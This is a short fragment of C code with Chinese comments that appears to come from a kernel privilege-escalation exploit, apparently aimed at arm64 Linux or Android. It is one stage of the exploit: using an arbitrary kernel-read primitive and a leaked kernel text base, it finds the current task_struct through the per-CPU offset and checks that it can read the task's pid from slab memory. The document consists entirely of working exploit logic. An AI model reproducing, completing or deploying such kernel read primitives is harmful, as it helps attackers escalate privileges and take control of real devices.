        /* ---------- 阶段 6 探针：测试 kread 能否读 task_struct（slab）----------
         * 用退出码回报：250=slab 读成功且 pid 匹配；251=slab 读成功但 pid 不匹配；
         * 60+errno=读失败；21=task 指针奇怪；若 usercopy_abort 触发则会 panic/重启。 */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0;
          noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          if (taskp < 0xffffffc000000000ULL) return 21;
          errno = 0;
          uint32_t pid_le = 0;
          ssize_t r = noh_kread(hfd, (uintptr_t)(taskp + 0x7b0), &pid_le, 4);
          int re = errno;
          if (r == 4) {
            if ((int)pid_le == (int)getpid()) return 250;
            return 251;
          }
          return 60 + (re > 20 ? 20 : re);
        }
